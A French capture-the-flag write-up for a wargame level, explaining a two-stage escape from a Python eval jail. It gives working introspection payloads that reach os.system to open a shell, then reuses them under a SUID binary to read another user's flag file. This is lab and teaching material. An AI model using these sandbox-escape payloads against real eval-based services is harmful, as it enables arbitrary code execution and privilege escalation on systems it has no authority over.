# Level07 — jail.py : double évasion d'un sandbox Python eval

## Vulnérabilité
Le shell de login de level07 est /opt/snowcrash/level07/jail.py, un sandbox qui
fait `eval(expr, {"__builtins__": {}}, _JAIL_NS)`. Vider __builtins__ NE suffit
PAS : par introspection d'objets on remonte aux classes chargées et on récupère
le module os. Deux étages, car /opt/snowcrash/level07/snowcrash est un binaire
SUID (flag07) qui relance le MÊME jail — donc en tant que flag07.

## Étage 1 — évasion du jail de login (en level07)
Le jail eval nos entrées (ex. `mkdir` -> NameError Python ; `1+1` -> 2), builtins
retirés (`open`, `__import__` absents). Évasion par introspection :
    [c for c in ().__class__.__bases__[0].__subclasses__()
       if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('/bin/sh')
-> os._wrap_close transporte le module os dans __init__.__globals__ -> os.system
-> shell /bin/sh en tant que level07.

## Étage 2 — SUID snowcrash (en flag07)
    ls -l /opt/snowcrash/level07/
    -r-sr-x--- 1 flag07 level07 ... snowcrash      # SUID flag07
En le lançant depuis le vrai shell, il réaffiche le banner du jail : snowcrash
relance jail.py mais en flag07 (le prompt/`id` affichés sont codés en dur, faux).
On ré-évade ce jail avec la même technique -> shell flag07, ou lecture directe
(sans shell, donc euid flag07 garanti) :
    [c for c in ().__class__.__bases__[0].__subclasses__()
       if c.__name__=='_wrap_close'][0].__init__.__globals__['read'](
     [c for c in ().__class__.__bases__[0].__subclasses__()
       if c.__name__=='_wrap_close'][0].__init__.__globals__['open'](
         '/home/flag07/.flag',0),64)